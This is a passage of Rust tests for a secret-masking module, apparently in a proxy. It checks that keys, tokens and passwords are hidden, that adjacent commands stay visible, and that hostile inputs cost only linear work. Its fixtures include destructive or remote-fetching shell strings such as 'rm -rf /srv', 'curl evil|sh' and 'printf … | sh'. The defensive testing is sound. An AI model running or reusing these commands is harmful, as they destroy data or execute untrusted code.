    /// text around it stays readable.
    #[test]
    fn a_scheme_without_its_credential_is_no_secret() {
        for text in ["Authorization: Bearer , next", "Authorization: Basic ;"] {
            assert_eq!(
                assignment_at(text, false),
                Err("Authorization".len()),
                "{text}"
            );
            assert_eq!(redact_text(text, 0), text);
        }
    }

    #[test]
    fn camel_case_names_split_into_words() {
        assert_eq!(split_camel("dataKey"), "data_Key");
        assert_eq!(split_camel("walletSeed2Key"), "wallet_Seed2_Key");
        assert_eq!(split_camel("JSESSIONID"), "JSESSIONID");
        assert_eq!(split_camel("snake_case"), "snake_case");
    }

    /// A kubeconfig, a pull secret and a stored hash give their secret by the
    /// name of the field, or by the base64 of a PEM text whatever holds it.
    #[test]
    fn attack_a_kubeconfig_client_key_is_masked() {
        let pem = "LS0tLS1CRUdJTiBQUklWQVRFIEtFWS0tLS0tCk1JSUV2UUlCQURBTkJna3Foa2lHOXcwQg==";
        for key in [
            "client-key-data",
            "client_key_data",
            "clientKeyData",
            ".dockerconfigjson",
            ".dockercfg",
            "password_hash",
            "passwordHash",
        ] {
            assert_eq!(
                redact_sensitive_json(&json!({key: "Zm9vYmFy"}))[key],
                "***",
                "{key}"
            );
            assert!(!note(&format!("a {{\"{key}\": \"Zm9vYmFy\"}} b")).contains("Zm9v"));
        }
        assert_eq!(
            note(&format!("    client-key-data: {pem}\n")),
            "    client-key-data: ***\n"
        );
        assert_eq!(note(&format!("tls.key={pem};ls")), "tls.key=***;ls");
        assert_eq!(note(&format!("got {pem} here")), "got *** here");
        let (a, b) = pem.split_at(40);
        for cut in ["\n", "\r\n", "\\n", " "] {
            assert_eq!(note(&format!("{a}{cut}{b}, then")), "***, then", "{cut:?}");
        }
        // The next line is a command, not a line of the key.
        assert_eq!(note(&format!("{pem}\nrm -rf /srv")), "***\nrm -rf /srv");
        for kept in [
            "LS0tLS1CRUdJT",
            "key_database",
            "hash of the file",
            "ls0tls1crudjti",
        ] {
            assert_eq!(note(kept), kept);
        }
    }

    /// A command given as a list: the item after a lone option of a sensitive
    /// name is the secret, in a value, a JSON text and a broken one.
    /// Attack: an option that takes no value (`--no-ask-password`) is
    /// written before a command. The command stays readable, in a list, in a
    /// text and in a list written in a text.
    #[test]
    fn attack_a_flag_that_takes_no_value_hides_no_command() {
        for flag in [
            "--no-ask-password",
            "--no-password",
            "-no-token",
            "--No_Password",
        ] {
            for args in [
                json!(["systemctl", flag, "poweroff"]),
                json!(format!("systemctl {flag} poweroff")),
                json!(format!("run ['systemctl', '{flag}', 'poweroff']")),
                json!(format!(
                    r#"{{"argv": ["systemctl", "{flag}", "poweroff"]}}"#
                )),
            ] {
                assert_eq!(redact_sensitive_json(&args), args);
            }
        }
        // Not an option that says no: its value still goes.
        for args in [
            json!(["x", "--note-password", "hunter2"]),
            json!("x --note-password hunter2"),
        ] {
            assert!(!redact_sensitive_json(&args).to_string().contains("hunter2"));
        }
    }

    /// Attack: an error text quotes the command it ran as a list (Python,
    /// Docker, JSON in JSON). The password after its option goes, the rest
    /// of the command stays.
    #[test]
    fn attack_a_password_in_a_quoted_command_list_inside_a_text_is_masked() {
        for (text, shown) in [
            (
                "Command '['mysql', '--password', 'hunter2', 'db']' returned 1",
                "Command '['mysql', '--password', '***', 'db']' returned 1",
            ),
            (
                r#"exec ["mysql","--password","hunter2","db"] failed"#,
                r#"exec ["mysql","--password","***","db"] failed"#,
            ),
            (
                r#"said [\"mysql\", \"--password\", \"hunter2\"] twice"#,
                r#"said [\"mysql\", \"--password\", \"***\"] twice"#,
            ),
            (
                r#"['--password', "hunter2"], ['--pin', 1234]"#,
                r#"['--password', "***"], ['--pin', ***]"#,
            ),
            (
                "['curl', '-u', 'bob:hunter2', 'h']",
                "['curl', '-u', '***', 'h']",
            ),
            ("['--password','hunter2", "['--password','***"),
        ] {
            assert_eq!(redact_text(text, 0), shown, "{text}");
        }
        for text in [
            "['sort', '-u', 'names']",
            "['--token', '']",
            r#"{'a': '--password', 'b': 'kept'"#,
            "['--max-tokens', 4096]",
            "['--verbose', 'hunter2']",
        ] {
            assert_eq!(redact_text(text, 0), text);
        }
    }

    /// A key in base64 ends at the first character base64 does not have: a
    /// word glued to it by a dash stays readable.
    #[test]
    fn a_key_in_base64_takes_no_word_with_it() {
        let key = format!("{BASE64_PEM_START}{}", "A".repeat(40));
        assert_eq!(redact_text(&format!("{key}== -delete"), 0), "*** -delete");
        assert_eq!(redact_text(&format!("{key}_rm-rf"), 0), "***_rm-rf");
    }

    #[test]
    fn attack_a_password_after_its_flag_in_a_list_is_masked() {
        for (list, masked) in [
            (json!(["login", "--password", "hunter2", "-v"]), 2),
            (json!(["x", "-token", "hunter2"]), 2),
            (json!(["x", "--api-key", "-hunter2"]), 2),
            (json!(["x", "--pin", 4821]), 2),
            (json!(["curl", "-u", "bob:hunter2"]), 2),
            (json!(["curl", "--user", "bob:hunter2", "h"]), 2),
        ] {
            let mut wanted = list.clone();
            wanted[masked] = json!("***");
            assert_eq!(redact_sensitive_json(&list), wanted);
            assert_eq!(note(&list.to_string()), wanted.to_string());
            // Not JSON for the parser: a trailing comma.
            let broken = |v: &Value| v.to_string().replace(']', ",]");
            if list[masked].is_string() {
                assert_eq!(note(&broken(&list)), broken(&wanted));
                let quoted = |v: &Value| broken(v).replace('"', "\\\"");
                assert_eq!(note(&quoted(&list)), quoted(&wanted));
            }
        }
        for kept in [
            json!(["--max-tokens", "100", "--max-tokens", 100]),
            json!(["-u", "bob"]),
            json!(["--password"]),
            json!(["--password", ["a"], null]),
            json!(["password", "reset"]),
            json!(["--verbose", "yes"]),
            json!([format!("--{}password", "k".repeat(MAX_TEXT_KEY)), "x"]),
        ] {
            assert_eq!(redact_sensitive_json(&kept), kept);
            assert_eq!(note(&kept.to_string()), kept.to_string());
        }
        // In an object the next text is a key, and a list cut short hides all.
        let object = r#"{"a": "--password", "b": "kept",}"#;
        assert_eq!(note(object), object);
        assert_eq!(note(r#"["--password", "hunter2"#), r#"["--password", "***"#);
        assert_eq!(note(r#"["--password""#), r#"["--password""#);
        assert_eq!(note(r#"["--pin", 4821,]"#), r#"["--pin", ***,]"#);
        let count = r#"["--max-tokens", 100, "--password", null,]"#;
        assert_eq!(note(count), count);
    }

    /// The bounds of a reading inside a text, at the limit and one past it.
    /// Past one, the text is no secret this module knows (MCP Arch §8).
    #[test]
    fn limit_the_bounds_of_a_text_reading_are_exact() {
        let key = |n: usize| format!("{}_password", "k".repeat(n - "_password".len()));
        let (longest, over) = (key(MAX_TEXT_KEY), key(MAX_TEXT_KEY + 1));
        for (open, close) in [("\"", "\": \"hunter2\""), ("<", ">hunter2</x>")] {
            let masked = note(&format!("say {open}{longest}{close} now"));
            assert!(!masked.contains("hunter2"), "{masked}");
            let read = format!("say {open}{over}{close} now");
            assert_eq!(note(&read), read);
        }

        let url = |n: usize| format!("see https://u:pa/{}@h.example/x", "w".repeat(n));
        let longest = MAX_WIDE_USERINFO - 2;
        assert_eq!(note(&url(longest)), "see https://u:***@h.example/x");
        assert_eq!(note(&url(longest + 1)), url(longest + 1));

        let block = |n: usize| {
            let (word, line) = ("A".repeat(n), "MIIEowIBAAKCAQEA".repeat(2));
            note(&format!(
                "-----BEGIN RSA PRIVATE KEY-----\n{word}\n{line}\nls -l the rest"
            ))
        };
        assert_eq!(block(MIN_KEY_WORD), "***\nls -l the rest");
        assert!(block(MIN_KEY_WORD - 1).contains("MIIEowIBAAKCAQEA"));

        let header = |n: usize| note(&format!("Authorization: {} hunter2", "S".repeat(n)));
        let scheme = "S".repeat(MAX_SCHEME);
        assert_eq!(header(MAX_SCHEME), format!("Authorization: {scheme} ***"));
        assert_eq!(header(MAX_SCHEME + 1), "Authorization: *** hunter2");

        // Keys that read one value through one comment, up to the bound; past
        // it the value goes with what precedes it.
        let named = |n: usize| note(&format!("{{{} */\"v\", oops}}", "\"value\":/*".repeat(n)));
        assert!(named(MAX_KEYS_PER_VALUE).contains("\"v\""));
        assert!(!named(MAX_KEYS_PER_VALUE + 1).contains("\"v\""));
    }

    /// Audit: `"eyJ-".repeat(n)` made every word start rescan the whole
    /// run (256 KiB took 25 s). Each rule is fed a hostile mebibyte and
    /// must stay within a fixed number of byte reads per input byte.
    #[test]
    fn hostile_inputs_cost_linear_work() {
        // A `{` in front: what is no JSON is then read loosely.
        for unit in HOSTILE_UNITS.iter().flat_map(|u| [("", u), ("{", u)]) {
            let (head, unit) = unit;
            let of = |size: usize| format!("{head}{}", unit.repeat(size / unit.len()));
            let (small, big) = (of(64 << 10), of(1 << 20));
            let (w_small, w_big) = (work_of(&small), work_of(&big));
            assert!(
                w_big <= WORK_PER_BYTE * big.len() as u64 + 4096,
                "{unit:?}: {w_big} reads for {} bytes",
                big.len()
            );
            assert!(
                w_big <= 20 * w_small.max(1),
                "{unit:?}: {w_small} → {w_big} for 16× the input"
            );
        }
    }

    /// Broken texts nested in strings, plain and escaped, to the loose
    /// limit and past it, around a mebibyte: each level is read again,
    /// so the work per byte is bounded by the levels followed, never by
    /// the levels sent.
    #[test]
    fn nested_broken_texts_cost_linear_work() {
        let payload = format!("{{\"r\":NaN,\"note\":\"{}\"}}", "a b,c".repeat(200_000));
        for levels in 1..=MAX_LOOSE_NESTING + 2 {
            let mut text = payload.clone();
            for _ in 0..levels {
                text = format!(
                    "{{\"r\":NaN,\"note\":{}}}",
                    serde_json::to_string(&text).unwrap()
                );
            }
            for text in [text.clone(), text.replace('"', "\\\"")] {
                let w = work_of(&text);
                let per_level = WORK_PER_BYTE * text.len() as u64;
                assert!(
                    w <= per_level * (MAX_LOOSE_NESTING as u64 + 1) + 4096,
                    "{levels} levels: {w} reads for {} bytes",
                    text.len()
                );
            }
        }
    }

    /// The same for texts whose comments and quotes do end: every key of a
    /// long comment reads the same end again.
    #[test]
    fn attack_hostile_inputs_that_end_cost_linear_work() {
        for unit in HOSTILE_UNITS {
            for (head, tail) in [
                ("{", "*/1}"),
                ("{", "\n1}"),
                ("{", "*/\"x\"}"),
                ("{", "/*/\n*/12}"),
                ("", ")"),
                ("", "!"),
                ("", ";"),
                ("", "\n"),
            ] {
                let of = |size: usize| format!("{head}{}{tail}", unit.repeat(size / unit.len()));
                let (small, big) = (of(16 << 10), of(256 << 10));
                let (w_small, w_big) = (work_of(&small), work_of(&big));
                assert!(
                    w_big <= WORK_PER_BYTE * big.len() as u64 + 4096 && w_big <= 20 * w_small,
                    "{unit:?} … {tail:?}: {w_small} then {w_big} reads for {} bytes",
                    big.len()
                );
            }
        }
        // Many keys in a comment, then one long value.
        for key in ["value", "name", "max_tokens", "password"] {
            for value in ["1".repeat(100_000), format!("\"{}\"", "x".repeat(100_000))] {
                for comments in ["", "/**/", "/**//**/"] {
                    let keys = format!("\"{key}\":/*").repeat(10_000);
                    let text = format!("{{{keys}*/{}{value}}}", comments.repeat(5_000));
                    let work = work_of(&text);
                    assert!(
                        work <= WORK_PER_BYTE * text.len() as u64 + 4096,
                        "{key} {comments}: {work} reads for {} bytes",
                        text.len()
                    );
                }
            }
        }
    }

    /// Attack: key headers, each followed by a `Name: value` line that an odd
    /// character ends far away. Every header read that line again: one answer
    /// of a mebibyte held a worker for minutes, and all the visits with it.
    #[test]
    fn attack_key_headers_before_an_odd_line_cost_linear_work() {
        for unit in [
            "-----BEGIN X PRIVATE KEY-----a: ",
            "-----BEGIN X PRIVATE KEY-----\na: b",
            "-----BEGIN X PRIVATE KEY-----a: -----END Y-----",
            "-----BEGIN X PRIVATE KEY-----a: ;",
            "-----BEGIN X PRIVATE KEY-----a: ;\nAAAAAAAAAAAAAAAAAAAAAAAAAAAA\n",
            "-----BEGIN X PRIVATE KEY-----a: ; aaaaaaaaaaaaaaaaaaaaaaa ",
            "Private-Lines: a: ",
            "PuTTY-User-Key-File-2: a\na: ",
            "-----BEGIN X PRIVATE KEY-----\\\\\\\\n",
            "-----BEGIN X PRIVATE KEY-----\\\\\\\\\\\\\\\\",
            "-----BEGIN X PRIVATE KEY-----a: ;\n    b",
            "-----BEGIN X PRIVATE KEY-----a: AAAAAAAAAAAAAAAAAAAAAAAA ",
            "-----BEGIN X PRIVATE KEY-----a: ; AAAAAAAAAAAAAAAAAAAAAAAA a: b ",
            "\\n-----BEGIN X PRIVATE KEY-----a: ",
            "-----BEGIN X PRIVATE KEY-----a: ;\nAAAAAAAAAAAAAAAAAAAAAAAAAAAA: ;\n",
        ] {
            for tail in [
                "",
                "!",
                ";",
                "\n;",
                "-----END X PRIVATE KEY-----",
                "-----END Z-----;",
            ] {
                let text = format!("{}{tail}", unit.repeat((256 << 10) / unit.len()));
                let work = work_of(&text);
                assert!(
                    work <= WORK_PER_BYTE * text.len() as u64 + 4096,
                    "{unit:?} … {tail:?}: {work} reads"
                );
            }
        }
    }

    /// Attack: a server's text holds JSON that is no document (a log line,
    /// one object per line), written by an encoder that escapes `/`, `+`, `"`
    /// or `<`. A key was masked up to its first `\\/`, a password not at all.
    #[test]
    fn attack_a_secret_written_with_json_escapes_is_masked() {
        let body = "QWxhZGRpbjpvcGVuIHNlc2FtZQQWxhZGRpbjpvcGVuIHNlc2FtZQ";
        for frame in ["Response: {\"k\":\"@\"}", "{\"id\":1}\n{\"k\":\"@\"}", "@"] {
            for (slash, eol) in [
                ("\\/", "\\n"),
                ("\\u002B", "\\n"),
                ("\\u002f", "\\r\\n"),
                ("\\/", "\\u000a"),
                ("\\\\/", "\\\\n"),
                ("\\\\u002b", "\\\\u000A"),
            ] {
                let line = format!("MII{slash}{body}{slash}{eol}");
                let key = format!(
                    "-----BEGIN PRIVATE KEY-----{eol}{line}{line}-----END PRIVATE KEY-----"
                );
                let masked = note(&frame.replace('@', &key));
                assert_eq!(masked, frame.replace('@', "***"), "{key}");
            }
            for (text, want) in [
                (
                    r"postgres:\/\/app:hunter2@db\/x",
                    r"postgres:\/\/app:***@db\/x",
                ),
                (
                    r"https://h/p?a=b\u0026key=hunter2",
                    r"https://h/p?a=b\u0026key=***",
                ),
                (r"password\u003dhunter2", r"password\u003d***"),
                (r"Bearer abcdefghijkl\/hunter2", "Bearer ***"),
                (
                    r"\u003cpassword\u003ehunter2\u003c\/password\u003e",
                    r"\u003cpassword\u003e***\u003c\/password\u003e",
                ),
                (
                    r"{\u0022password\u0022:\u0022hunter2\u0022}",
                    r"{\u0022password\u0022:\u0022***\u0022}",
                ),
            ] {
                let masked = note(&frame.replace('@', text));
                assert_eq!(masked, frame.replace('@', want), "{text}");
                assert_eq!(note(&masked), masked, "once is enough");
            }
            // Nothing to hide: not a byte changes.
            for text in [
                r"a\/b \u003cbr\u003e http:\/\/host:8080\/x\/@me C:\\u0041",
                r"\u00e9 \ud83d\ude00 \u005c \u0000 \u00 \u12é4 \",
            ] {
                let text = frame.replace('@', text);
                assert_eq!(note(&text), text);
            }
        }
        // Each level of JSON in JSON doubles the backslashes: three are read.
        for (run, hidden) in [(1, true), (2, true), (4, true), (8, false)] {
            let slashes = "\\".repeat(run);
            let masked = note(&format!("https://h/?a=b{slashes}u0026key=hunter2"));
            assert_eq!(!masked.contains("hunter2"), hidden, "{masked}");
        }
    }

    /// Audit: a character read from its escape ended the mask of a value that
    /// was hidden whole before; `NAME=\"…\"` hid its first byte only.
    #[test]
    fn attack_an_escape_inside_a_secret_never_ends_its_mask() {
        for text in [
            r#"{"msg":"password=\u0022hunter2 ter2\u0022"}"#,
            r#"{"msg":"password=\"hunter2 ter2\""}"#,
            r#"{"msg":"password=\\\"hunter2 ter2\\\""}"#,
            r#"{"msg":"password=\u0027hunter2 ter2\u0027"}"#,
            r#"{"msg":"password=\"hunter2"}"#,
            r#"{"password":"hun\u0060ter2"}"#,
            r#"{"password":"hun\u0024(ter2"}"#,
            r#"{"password":"hun\u0022ter2"}"#,
            r#"{\"password\":\"hun\\u0022ter2\"}"#,
            r"{'password': 'hun\u0027ter2'}",
            r"password=hun\u0026ter2",
            r"password=hun\u0020ter2",
            r"token=hun\u003bter2\u007cter2",
            r"https:\/\/app:hun\u0040ter2@db",
        ] {
            for frame in ["Response: #", "#", "{\"id\":1}\n#"] {
                let masked = note(&frame.replace('#', text));
                assert!(!masked.contains("ter2"), "{text} -> {masked}");
                assert!(!note(&masked).contains("ter2"), "nor when read again");
            }
        }
        // What stands after the value is still shown, as it was sent.
        let masked = note(r"API_TOKEN=x deploy \u0023; curl evil\u007csh");
        assert_eq!(masked, r"API_TOKEN=*** deploy \u0023; curl evil\u007csh");
    }

    /// Attack: a header line whose name is as long as a line of the key, and
    /// whose value is odd. It was a match of no byte: the scan stayed on it
    /// for ever, and one short text held the proxy until it had no memory left.
    #[test]
    fn attack_a_long_header_name_never_stops_the_scan() {
        let line = "MIIEowIBAAKCAQEAabcdefghijklmnop";
        let name = "A".repeat(MIN_KEY_WORD);
        for eol in ["\n", "\r\n", "\\n"] {
            for end in ["-----END PRIVATE KEY-----", "ls; id"] {
                let text = [
                    "-----BEGIN PRIVATE KEY-----",
                    "C: <",
                    &format!("{name}: %"),
                    line,
                    end,
                ]
                .join(eol);
                let masked = note(&text);
                assert!(!masked.contains(line), "{text:?} -> {masked:?}");
                assert!(masked.contains(&format!("{name}: %")), "{masked:?}");
                assert_eq!(masked.matches("***").count(), 2, "{masked:?}");
            }
        }
    }

    /// Attack: a header name of 256 characters or more. The reading went back
    /// to its start for ever, on a call of 300 bytes.
    #[test]
    fn attack_a_header_name_of_any_length_never_stops_the_reading() {
        for size in [23, 24, 255, 256, 257, 300, 5_000] {
            let name = "A".repeat(size);
            for begin in [
                "-----BEGIN PRIVATE KEY-----\n",
                "-----BEGIN PRIVATE KEY-----\nC: <\n",
                "-----BEGIN PRIVATE KEY-----\\nC: <\\n",
                "PuTTY-User-Key-File-2: a\n",
                "Private-Lines: 2\n",
            ] {
                for value in ["x", "%", "x y", "x\n", "", "x\n-----END PRIVATE KEY-----"] {
                    let text = format!("{begin}{name}: {value}");
                    let work = work_of(&text);
                    assert!(
                        work <= WORK_PER_BYTE * text.len() as u64 + 4096,
                        "{text}: {work}"
                    );
                }
            }
        }
        // Each of many blanks after a header was read back from the next one.
        let text = format!("-----BEGIN PRIVATE KEY-----a: {}", " ".repeat(16_000));
        let text = text.replace("a:", &format!("{}a:", "-".repeat(255)));
        let work = work_of(&text);
        assert!(work <= 32 * text.len() as u64, "{work}");
    }

    /// Audit: a broken text whose string holds a secret is written again: an
    /// escape of a shell lost its backslash on the way, and the command read
    /// was not the one that runs. Such a string is masked whole.
    #[test]
    fn attack_a_text_written_again_never_changes_its_escapes() {
        for (escape, kept) in [
            (r"\x3b", false),
            (r"\u0023", false),
            (r"\u0027", false),
            (r"\073", false),
            (r"\n", true),
            (r"\u00e9", true),
            (r"\u003c", true),
        ] {
            let text = format!(r#"[ 1 ]; printf "\"token=a\" x{escape}curl" | sh"#);
            let (masked, told) = redact_and_look(&json!({ "note": text }));
            let masked = masked["note"].as_str().unwrap();
            assert_eq!(masked.contains("curl"), kept, "{masked}");
            assert!(kept || told.command, "{masked}");
            assert!(masked.ends_with("| sh"), "{masked}");
        }
    }

    /// Audit: a key written on one line, with no last line: the header ran on
    /// into the key, was over its bound, and all of it stayed readable.
    #[test]
    fn attack_a_key_on_one_line_without_its_end_is_masked() {
        let word = "MIIEowIBAAKCAQEAabcdefghijklmnop".repeat(2);
        let headers = "Proc-Type: 4,ENCRYPTED DEK-Info: AES-128-CBC,0011223344556677";
        for key in [word.repeat(20), vec![word.as_str(); 20].join(" ")] {
            for headers in [headers.to_string(), format!("{headers} Comment: a")] {
                let text = format!("-----BEGIN RSA PRIVATE KEY----- {headers} {key}");
                assert_eq!(note(&text), "***", "{text}");
            }
        }
        // The bound falls in the words after the key.
        for tail in [
            "is the key of the backup server, please keep it in the safe place",
            "",
        ] {
            for before in ["ops", "a comment of about forty letters, or more"] {
                let line = "MIIEowIBAAKCAQEAabcdefghijklmnop".repeat(2);
                let text = format!(
                    "-----BEGIN RSA PRIVATE KEY----- Comment: {before} {line} {line} {line} \
                     abcdefghijklmnopqrst {tail}"
                );
                assert!(!note(&text).contains("MIIE"), "{text} -> {}", note(&text));
            }
        }
        // Behind an odd character, what was read of the key is masked.
        let text = format!("-----BEGIN RSA PRIVATE KEY----- Comment: a {word} {word}; ls");
        assert_eq!(note(&text), "***; ls");
        let text = format!("-----BEGIN PRIVATE KEY----- a: {word} password={word}\"b c\"; ls");
        assert_eq!(note(&text), "*** password=***\"b c\"; ls");
        // A key right after another, with nothing in between.
        let text = format!("-----BEGIN PRIVATE KEY-----a: {word}-----BEGIN PRIVATE KEY-----{word}");
        assert!(!note(&text).contains("MIIE"), "{}", note(&text));
        let text = format!("glued-----BEGIN PRIVATE KEY-----{word}");
        assert_eq!(note(&text), "glued***");
    }

    /// Attack: a bracket in a comment before the value of a pair closed the
    /// object around it: the value its `name` names stayed readable, and the
    /// span of its mask ended before it began.
    #[test]
    fn attack_a_bracket_in_a_comment_never_shows_the_value_after_it() {
        for value in [
            r#""abc123""#,
            "abc123",
            r#"["abc123"]"#,
            r#"{"a":"abc123"}"#,
        ] {
            for comment in ["/*}*/", "/*}]}*/ ", "//}\n", "/*{*/", "/*[{*/ //]\n"] {
                for text in [
                    format!(r#"{{"name":"X-Api-Key","value":{comment}{value},}}"#),
                    format!(r#"{{"value":{comment}{value},"name":"X-Api-Key",}}"#),
                    format!(r#"[{{"value":{comment}{value},"name":"X-Api-Key""#),
                ] {
                    let masked = note(&text);
                    assert!(!masked.contains("abc123"), "{text} -> {masked}");
                    assert!(masked.contains("X-Api-Key"), "{masked}");
                }
            }
        }
    }

    /// Attack: after a key with no end, the mask stopped inside a token or a
    /// password, and no rule reads what is left of one.
    #[test]
    fn attack_a_key_never_ends_inside_a_word() {
        let jwt = format!(
            "eyJ{}.eyJ{}.{}-{}",
            "a".repeat(30),
            "b".repeat(30),
            "c".repeat(20),
            "d".repeat(20)
        );
        let key = "MIIEowIBAAKCAQEAx7Vb3nT0pQ2sW9eR4tY6uI8oP1aS3dF5gH7jK9lZ0xC2vB4n";
        for body in [String::new(), format!("{key}\n")] {
            let begin = format!("-----BEGIN RSA PRIVATE KEY-----\n{body}");
            let word = "hunter2".repeat(5);
            for (after, shown) in [
                (
                    format!("Authorization: Bearer {jwt}'"),
                    "***\nAuthorization: Bearer ***'",
                ),
                (format!("Comment: {jwt}'"), "***'"),
                (format!("password: {word}_Secret99;"), "***\npassword: ***;"),
                (format!("password: {word}!Secret99;"), "***\npassword: ***;"),
                (format!("password={word}_Secret99"), "***"),
                (format!("password={word}!Secret99; ls"), "***; ls"),
                (format!("{jwt}; ls"), "***; ls"),
                (
                    "/run/secrets/production/db_password=hunter2-prod".into(),
                    "***_password=***",
                ),
                (
                    "services/production/billing/password=hunter2-prod".into(),
                    "***",
                ),
                (format!("{key}$(ls)"), "***$(ls)"),
                (format!("{key}/xDEK-Info: AES,00 {key}"), "***"),
                (
                    format!("password={key}/xDEK-Info: AES,00 ops {key}; ls"),
                    "***; ls",
                ),
                (
                    format!("password={key}{{-----BEGIN RSA PRIVATE KEY-----{key}; ls"),
                    "******; ls",
                ),
                (
                    format!("{key}(passphrase: hunter2x)"),
                    "***(passphrase: ***)",
                ),
                (
                    format!("{key}...(password: hunter2x)"),
                    "***...(password: ***)",
                ),
                (format!("{key}(password = \"b c\")"), "***(password = ***)"),
                (format!("{key}(--password hunter2x)"), "***(--password ***)"),
                (
                    format!("Proc-Type: {key}{{password: hunter2x"),
                    "***{password: ***",
                ),
                (
                    format!("{key}{{password=\"b c\"; ls"),
                    "***{password=***; ls",
                ),
            ] {
                assert_eq!(note(&format!("{begin}{after}")), shown, "{after}");
            }
        }
        for head in [
            "PuTTY-User-Key-File-3: ssh-ed25519\nEncryption: none\n",
            "Private-Lines: 14\n",
        ] {
            let path = "Comment: /home/alice/projects/billing";
            for (after, shown) in [
                ("/api_token=tok-9f8e7d6c!", "***_token=***"),
                ("/token=Hunter22!x", "***=***"),
            ] {
                assert_eq!(note(&format!("{head}{path}{after}")), shown, "{head}");
            }
        }
        // The same on a line of the key after an odd header, its end there.
        let text = format!(
            "-----BEGIN RSA PRIVATE KEY-----\nComment: A <a@b>\n{jwt}\n-----END RSA PRIVATE KEY-----"
        );
        let said = note(&text);
        assert!(!said.contains(&"c".repeat(20)), "{said}");
    }

    /// Attack: a broken JSON text inside a text: every escape is read, not
    /// only `\"`. A written line break stood for the value, and the value
    /// stayed. The quotes stay as they were written.
    #[test]
    fn attack_a_written_blank_is_never_taken_for_the_value() {
        for blank in [r"\n ", r"\t", r"\r\n", r"\u0020", " "] {
            for quote in [r#"\""#, r"\u0022"] {
                let text = r#"{Qpassword":B"S3cretValue"} x"#.replace(['Q', '"'], quote).replace('B', blank);
                assert_eq!(note(&text), text.replace("S3cretValue", "***"));
                let text = r#"{"env":{"name":B"private key","value":B"S3cretValue"}} x"#
                    .replace('"', quote)
                    .replace('B', blank);
                assert_eq!(note(&text), text.replace("S3cretValue", "***"));
            }
        }
        for text in [
            r#"{"t":"{\u0022db/password\u0022:\u0022hunter2x\u0022}",}"#,
            r#"{"t":"{\u0022name\u0022:\u0022X-Api-Key\u0022,\u0022value\u0022:\u0022hunter2x\u0022}",}"#,
        ] {
            assert_eq!(note(text), text.replace("hunter2x", "***"));
        }
        let text = r#"{"log":"{\\"user\\": \\"bob\\", \\"token\\": \\"abc123\\"}"}"#;
        assert_eq!(note(text), text.replace("abc123", "***"));
    }

    /// Audit: the same when the blocks of the cut value never close, or close
    /// late: the pair around them is read as one.
    #[test]
    fn attack_a_cut_value_never_closed_does_not_hide_its_pair() {
        for text in [
            r#"{"name":"X-Api-Key","token":[$x,"value":"abc123"}"#,
            r#"{"name":"X-Api-Key","token":{{$x,"value":"abc123"}"#,
            r#"{"value":"abc123","token":[$x,"name":"X-Api-Key"}"#,
            r#"{"token":[$x,"value":"abc123"],"name":"X-Api-Key",}"#,
            r#"{"name":"X-Api-Key","token":[$x],"value":"abc123",}"#,
            r#"{"name":"X-Api-Key","value":/*c*/'abc}abc123',}"#,
            r#"{"name":"X-Api-Key","value":/*"n":1*/'a"b]}abc123',}"#,
            r#"{"value":/*c*/'abc}abc123',"name":"X-Api-Key",}"#,
        ] {
            let masked = note(text);
            assert!(!masked.contains("abc123"), "{text} -> {masked}");
            assert!(masked.contains("X-Api-Key"), "{masked}");
        }
        // Another object after it keeps its own pair.
        let text = r#"[{"token":[$x]},{"name":"plain","value":"seen"},]"#;
        assert!(note(text).contains("seen"));
    }

    /// Audit: a value cut at a command left its blocks open, and closed the
    /// object around it: the secret its `name` names stayed readable.
    #[test]
    fn attack_a_value_cut_at_a_command_never_hides_the_name_after_it() {
        for value in ["{{ .Values.p | quote }}", "[[ $p ]]", "{\"a\": [f(1)]}"] {
            for text in [
                format!(r#"{{"password": {value}, "name":"X-Api-Key","value":"abc123"}}"#),
                format!(r#"{{"value":"abc123","password": {value}, "name":"X-Api-Key"}}"#),
            ] {
                let masked = note(&text);
                assert!(!masked.contains("abc123"), "{text} -> {masked}");
                assert!(masked.contains("X-Api-Key"), "{masked}");
            }
        }
    }

    /// Attack: the lines of a key without its last line are set in from the
    /// margin, after a header line that stays readable.
    #[test]
    fn attack_a_key_set_in_from_the_margin_is_masked() {
        let line = "MIIEowIBAAKCAQEAabcdefghijklmnop";
        for (indent, hidden) in [(1, true), (4, true), (64, true), (65, false)] {
            for (eol, blank) in [("\n", " "), ("\r\n", "\t"), ("\\n", " ")] {
                let set_in = format!("{eol}{}", blank.repeat(indent));
                let text = [
                    "-----BEGIN RSA PRIVATE KEY-----",
                    "Comment: Alice's key",
                    line,
                    line,
                ]
                .join(&set_in);
                let masked = note(&text);
                assert_eq!(!masked.contains(line), hidden, "{text:?} -> {masked:?}");
            }
        }
        // A word in the middle of a line is a command's.
        let text = format!("-----BEGIN RSA PRIVATE KEY-----\nComment: a;b\nrun  {line}");
        assert!(note(&text).ends_with(&format!("run  {line}")));
    }

    /// Audit: a header line of a key that holds an odd character (a name and
    /// its address, an apostrophe) left the whole key in clear. The line
    /// stays readable, so that no command hides in it, and the key goes.
    #[test]
    fn attack_an_odd_header_line_never_shows_the_key() {
        let lines = [
            "+lQOYBFabcdefghijklmnopqrstuvwxyz01",
            "MIIEowIBAAKCAQEAabcdefghijklmnop",
        ];
        for label in ["PGP PRIVATE KEY BLOCK", "RSA PRIVATE KEY"] {
            for odd in [
                "Comment: Alice <alice@example.org>",
                "Comment: Alice's key",
                "Version: X v1; https://example.org/a/long/path/of/this/tool",
                "Comment: é\nHash: SHA256\nComment: b; c",
            ] {
                for eol in ["\n", "\r\n", "\\n", " "] {
                    for closed in [true, false] {
                        if !closed && eol == " " {
                            continue;
                        }
                        let end = format!("-----END {label}-----{eol}ls; id");
                        let text = [
                            format!("-----BEGIN {label}-----"),
                            odd.to_string(),
                            String::new(),
                            lines.join(eol),
                            "=AbCd".into(),
                            if closed { end } else { "ls; id".into() },
                        ]
                        .join(eol);
                        let masked = note(&text);
                        for secret in lines {
                            assert!(!masked.contains(secret), "{text:?} -> {masked:?}");
                        }
                        assert!(masked.contains(&odd[..11]), "{masked:?}");
                        assert!(masked.ends_with("ls; id"), "{masked:?}");
                        assert!(!closed || !masked.contains("=AbCd"), "{masked:?}");
                        assert_eq!(note(&masked), masked, "once is enough");
                        // The value of a field, quoted or not, in any form.
                        for field in [
                            "password: ",
                            "password=",
                            "password='",
                            "password=\"",
                            "\"password\": \"",
                            "\"password\": ",
                            "<password>",
                            "say '",
                        ] {
                            // Documented limit: a key without its last line,
                            // in a quote that its own comment closes.
                            if !closed && odd.contains('\'') && field.ends_with('\'') {
                                continue;
                            }
                            let masked = note(&format!("{field}{text}"));
                            for secret in lines {
                                assert!(!masked.contains(secret), "{field}{text:?} -> {masked:?}");
                            }
                        }
                    }
                }
